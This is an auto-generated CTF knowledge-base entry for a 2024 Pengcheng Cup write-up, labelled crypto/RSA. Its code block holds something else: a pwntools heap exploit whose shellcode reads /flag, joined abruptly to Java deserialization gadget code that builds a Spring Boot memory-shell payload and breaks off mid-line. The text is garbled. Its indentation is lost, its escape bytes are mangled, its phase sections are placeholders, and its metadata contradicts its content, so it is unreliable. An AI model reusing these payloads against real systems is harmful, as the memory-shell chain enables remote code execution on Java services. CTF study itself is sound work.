# 2024鹏程杯 writeup by Mini-Venom

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-4B7A1ACA62926A0F`
> Repository: Dest1ny-Sec/Des-CTF-Knowledge
> Original path: CTF大赛WP集合/articles/2024鹏程杯_writeup_by_Mini-Venom.full.md
> Source: https://github.com/Dest1ny-Sec/Des-CTF-Knowledge/blob/f10349b4800ec704f7b2514618bc20ea97da5119/CTF大赛WP集合/articles/2024鹏程杯_writeup_by_Mini-Venom.full.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: crypto

**Category:** `crypto`
**Subcategory:** `rsa`
**Platform:** CTF大赛WP集合
**Difficulty:** 

## Description

Public ctf大赛wp集合 write-up for 2024鹏程杯 writeup by Mini-Venom.

## Concept

Public ctf大赛wp集合 write-up for 2024鹏程杯 writeup by Mini-Venom.

## Objective

Reproduce the documented solution for 2024鹏程杯 writeup by Mini-Venom and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2

## Tools

python, gdb, checksec, file, gmpy2, sage

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

```text
from pwn import *
from struct import pack
from ctypes import *
import base64
    #from LibcSearcher import *

context.terminal = ['tmux','splitw','-h']
def debug(c = 0):
if(c):
gdb.attach(p, c)
else:
gdb.attach(p)
pause()
def get_sb() : return libc_base + libc.sym['system'], libc_base + next(libc.search(b'/bin/shx00'))
#-----------------------------------------------------------------------------------------
s = lambda data : p.send(data)
sa = lambda text,data :p.sendafter(text, data)
sl = lambda data :p.sendline(data)
sla = lambda text,data :p.sendlineafter(text, data)
r = lambda num=4096 :p.recv(num)
rl = lambda text :p.recvuntil(text)
pr = lambda num=4096 :
print(p.recv(num))
inter = lambda :p.interactive()
l32 = lambda :
u32(p.recvuntil(b'xf7')[-4:].ljust(4,b'x00'))
l64 = lambda :
u64(p.recvuntil(b'x7f')[-6:].ljust(8,b'x00'))
uu32 = lambda :
u32(p.recv(4).ljust(4,b'x00'))
uu64 = lambda :
u64(p.recv(6).ljust(8,b'x00'))
int16 = lambda data :
int(data,16)
lg= lambda s, num :p.success('%s -&gt; 0x%x' % (s, num))
#-----------------------------------------------------------------------------------------

context(os='linux', arch='amd64', log_level='debug')

    #p = process('./cool_book')
p=remote('{target_ip}',8888)
elf = ELF('./cool_book')
libc = ELF('/lib/x86_64-linux-gnu/libc.so.6')
def add(idx, content):
sla(b'3.exitn', b'1')
sla(b'input idxn', str(idx))
sa(b'input contentn', content)
def free(idx):
sla(b'3.exitn', b'2')
sla(b'input idxn', str(idx))

rl(b'addr=')
heap_base=int16(r(14))

for i in range(46):
add(i,b'x90'*0x1)

sc=shellcraft.open('/flag')#pwntools自带的生成这个函数的代码

sc+=shellcraft.read(3,heap_base-0x100,0x30)

sc+=shellcraft.write(1,heap_base-0x100,0x30)

add(46,b'x90'*0x1)#heap_base+0x910
add(47,b'x90'*0x1)#heap_base+0x940
add(48,b'x90'*0x1)#heap_base+0x940

add(49,asm('mov rdi,0;mov rsi,rbp;pop rax;pop rcx;pop rdx;syscall'))#heap_base+0x9a0

lg('heap_base',heap_base)

    #gdb.attach(p,'b *$rebase(0x12c9)')

sla(b'3.exitn', b'3')
sleep(2)
s(b'x90'*0x40+asm(sc))
pr()
# pause()
package gadget.doubleunser;

import com.fasterxml.jackson.databind.node.POJONode;
import com.sun.org.apache.xalan.internal.xsltc.trax.TemplatesImpl;
import com.sun.syndication.feed.impl.ToStringBean;
import gadget.memshell.SpringBootMemoryShellOfController;
import javassist.*;
import org.apache.commons.beanutils.BeanComparator;
import org.springframework.aop.framework.AdvisedSupport;
import util.GadgetUtils;
import util.ReflectionUtils;
import util.SerializerUtils;

import javax.management.BadAttributeValueExpException;
import javax.xml.transform.Templates;
import java.io.ByteArrayInputStream;
import java.io.IOException;
import java.io.ObjectInputStream;
import java.lang.reflect.Constructor;
import java.lang.reflect.InvocationHandler;
import java.lang.reflect.Proxy;
import java.security.*;
import java.util.Base64;
import java.util.PriorityQueue;

public class JacksonToSignedObject {
public static void main(String[] args) throws Exception {
CtClass ctClass = ClassPool.getDefault().get("com.fasterxml.jackson.databind.node.BaseJsonNode");
CtMethod writeReplace = ctClass.getDeclaredMethod("writeReplace");
ctClass.removeMethod(writeReplace);
// 将修改后的CtClass加载至当前线程的上下文类加载器中
ctClass.toClass();

TemplatesImpl templates = GadgetUtils.createTemplatesImpl(SpringBootMemoryShellOfController.class);
POJONode node2 = new POJONode(templates);
BadAttributeValueExpException badAttributeValueExpException2 = new BadAttributeValueExpException(null);
ReflectionUtils.setFieldValue(badAttributeValueExpException2,"val",node2);

// BadAttributeValueExpException badAttributeValueExpException2 = new BadAttributeValueExpException(node2);

//二次反序列化
KeyPairGenerator kpg = KeyPairGenerator.getInstance("DSA");
kpg.initialize(1024);
KeyPair kp = kpg.generateKeyPair();
SignedObject signedObject = new SignedObject(badAttributeValueExpException2, kp.getPrivate(), Signature.getInstance("DSA"));

//触发SignedObject#getObject
POJONode node = new POJONode(signedObject);

BadAttributeValueExpException o = new BadAttributeValueExpException(null);
ReflectionUtils.setFieldValue(o,"val",node);
// ReflectionUtils.setFieldValue(queue, "queue", new Object[]{signedObject, signedObject});

byte[] payload = SerializerUtils.serialize(o);
System.out.println(Base64.getEncoder().encodeToString(payload));

SerializerUtils.unserialize(payload);
// ObjectInputStream ois = new MyInputStream(new ByteArrayInputStream(payload));
// ois.readObject();
}
public static Object makeTemplatesImplAopProxy() throws Exception {
AdvisedSupport advisedSupport = new AdvisedSupport();
// Object template = GadgetUtils.createTemplatesImpl(SpringBootMemoryShellOfController.class);
// Object template = GadgetUtils.createTemplatesImpl(SpringBootMemoryShellOfController.class);
// Object template = GadgetUtils.getTemplatesImplReverseShell()
Object template = GadgetUtils.getTemplatesImpl("calc");
advisedSupport.setTarget(template);
Constructor constructor = Class.forName("org.springframework.aop.framework.
```

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

**Expected:** ---
## 附图

[图片已移除]
[图片已移除]
[图片已移除]
[图片已移除]
[图片已移除]
[图片已移除]
[图片已移除]
[图片已移除]
[图片已移除]
[图片已移除]

## Source

- Repository: `Dest1ny-Sec/Des-CTF-Knowledge`
- Path: `CTF大赛WP集合/articles/2024鹏程杯_writeup_by_Mini-Venom.full.md`
- Commit: `f10349b4800ec704f7b2514618bc20ea97da5119`
- URL: https://github.com/Dest1ny-Sec/Des-CTF-Knowledge/blob/f10349b4800ec704f7b2514618bc20ea97da5119/CTF大赛WP集合/articles/2024鹏程杯_writeup_by_Mini-Venom.full.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
